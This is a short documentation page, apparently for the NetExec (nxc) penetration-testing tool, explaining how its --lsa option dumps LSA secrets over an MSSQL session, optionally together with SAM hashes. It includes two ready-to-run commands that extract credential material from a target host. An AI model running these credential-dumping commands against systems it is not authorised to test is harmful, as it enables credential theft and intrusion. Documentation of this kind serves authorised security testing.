# Dump LSA

### Dump LSA secrets over MSSQL using methods from secretsdump.py

`--lsa` is available on the **MSSQL** protocol (as with SMB/WinRM), so you can extract LSA secrets when you have admin via SQL without a separate registry hive workflow.

{% hint style="warning" %}
Requires local admin on the host (via the MSSQL session). Not a privilege escalation path by itself.
{% endhint %}

#### Usage

```bash
nxc mssql <ip> -u user -p 'PASSWORD' --lsa
```

You can combine this with `--sam` in a single run:

```bash
nxc mssql <ip> -u user -p 'PASSWORD' --sam --lsa
```

#### References

{% embed url="https://x.com/al3x_n3ff/status/1991904351841919097" %}
